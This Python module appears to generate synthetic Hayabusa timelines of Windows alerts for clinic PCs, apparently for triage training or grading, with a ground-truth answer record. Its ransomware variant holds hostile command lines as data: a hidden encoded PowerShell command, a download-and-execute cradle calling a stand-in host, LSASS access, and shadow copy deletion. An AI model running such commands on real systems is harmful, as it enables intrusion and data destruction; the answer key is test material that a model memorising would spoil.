"""Synthetic Hayabusa timelines for Windows endpoint triage.

Writes ``hayabusa json-timeline -L`` style JSONL for a few clinic PCs. The
``ransomware`` variant hides a hands-on-keyboard chain on one host (encoded
PowerShell, credential dumping, a new service, shadow copy deletion) among
routine informational and low alerts; ``benign`` has only the routine noise.
"""

from __future__ import annotations

import json
import random
from datetime import datetime, timedelta, timezone
from pathlib import Path
from typing import Any

HOSTS = ("FRONTDESK-01.northwind.local", "DENTIST-PC2.northwind.local", "BACKOFFICE-03.northwind.local")
START = datetime(2026, 11, 2, tzinfo=timezone.utc)

NOISE = (
    ("Logon (Network)", "info", 4624, "Sec", [], {"TgtUser": "svc_backup", "SrcIP": "198.51.100.20", "Type": 3}),
    ("Proc Exec", "info", 1, "Sysmon", [], {"Cmdline": "C:\\Program Files\\Dentrix\\dentrix.exe"}),
    ("Windows Defender Signature Update", "info", 2000, "Defender", [], {}),
    ("Failed Logon - Wrong Password", "low", 4625, "Sec", ["CredAccess"], {"TgtUser": "frontdesk", "SrcIP": "-"}),
    ("Scheduled Task Created", "low", 4698, "Sec", ["Persis"], {"Name": "\\GoogleUpdateTaskMachineUA"}),
)

ATTACK = (
    (0, "Suspicious Encoded PowerShell Command Line", "high", 1, "Sysmon", ["Exec"],
     {"User": "NORTHWIND\\frontdesk", "Cmdline": "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA..."}),
    (3, "PowerShell Download Cradle", "high", 4104, "PwSh", ["Exec", "C2"],
     {"ScriptBlock": "IEX (New-Object Net.WebClient).DownloadString('hxxp://192.0.2.99/a.ps1')", "SrcIP": "192.0.2.99"}),
    (11, "LSASS Process Memory Access", "crit", 10, "Sysmon", ["CredAccess"],
     {"SrcProc": "C:\\Users\\Public\\rundll32.exe", "TgtProc": "C:\\Windows\\System32\\lsass.exe", "User": "NORTHWIND\\frontdesk"}),
    (26, "New Service Installed", "med", 7045, "Sys", ["Persis", "PrivEsc"],
     {"Svc": "WinUpdSvc", "Path": "C:\\Users\\Public\\svc.exe"}),
    (40, "Remote Logon With Explicit Credentials", "high", 4648, "Sec", ["LatMov"],
     {"TgtUser": "administrator", "TgtSvr": "BACKOFFICE-03", "SrcIP": "198.51.100.31"}),
    (58, "Shadow Copies Deleted Via Vssadmin", "crit", 1, "Sysmon", ["Impact", "Evas"],
     {"Cmdline": "vssadmin.exe delete shadows /all /quiet", "User": "NORTHWIND\\administrator"}),
)


def _record(rng: random.Random, when: datetime, host: str, title: str, level: str, event_id: int, channel: str,
            tactics: list[str], details: dict[str, Any]) -> dict[str, Any]:
    return {
        "Timestamp": when.strftime("%Y-%m-%d %H:%M:%S.000 +00:00"),
        "RuleTitle": title,
        "Level": level,
        "Computer": host,
        "Channel": channel,
        "EventID": event_id,
        "RecordID": rng.randint(10_000, 9_999_999),
        "Details": details,
        "MitreTactics": tactics,
        "RuleFile": title.replace(" ", "_") + ".yml",
        "EvtxFile": f"C:\\collection\\{host.split('.')[0]}\\Windows\\System32\\winevt\\Logs\\{channel}.evtx",
    }


def write_timeline(variant: str, seed: int, evidence: Path) -> dict[str, Any]:
    if variant not in ("benign", "ransomware"):
        raise ValueError("variant must be 'benign' or 'ransomware'")
    rng = random.Random(f"endpoint:{variant}:{seed}")
    records = []
    for day in range(14):
        for host in HOSTS:
            for _ in range(rng.randint(4, 9)):
                title, level, event_id, channel, tactics, details = rng.choice(NOISE)
                when = START + timedelta(days=day, hours=rng.randint(12, 23), minutes=rng.randint(0, 59))
                records.append(_record(rng, when, host, title, level, event_id, channel, tactics, dict(details)))
    truth: dict[str, Any] = {"variant": variant, "compromised_host": None, "attack_record_ids": []}
    if variant == "ransomware":
        host = HOSTS[0]
        t0 = START + timedelta(days=11, hours=6, minutes=4)
        for minutes, title, level, event_id, channel, tactics, details in ATTACK:
            record = _record(rng, t0 + timedelta(minutes=minutes), host, title, level, event_id, channel, tactics, dict(details))
            records.append(record)
            truth["attack_record_ids"].append(str(record["RecordID"]))
        truth["compromised_host"] = host.lower()
    records.sort(key=lambda r: (r["Timestamp"], r["Computer"], r["RecordID"]))
    folder = evidence / "Hayabusa"
    folder.mkdir(parents=True, exist_ok=True)
    with (folder / "timeline.jsonl").open("w", encoding="utf-8") as handle:
        for record in records:
            handle.write(json.dumps(record, ensure_ascii=False) + "\n")
    truth["records"] = len(records)
    return truth
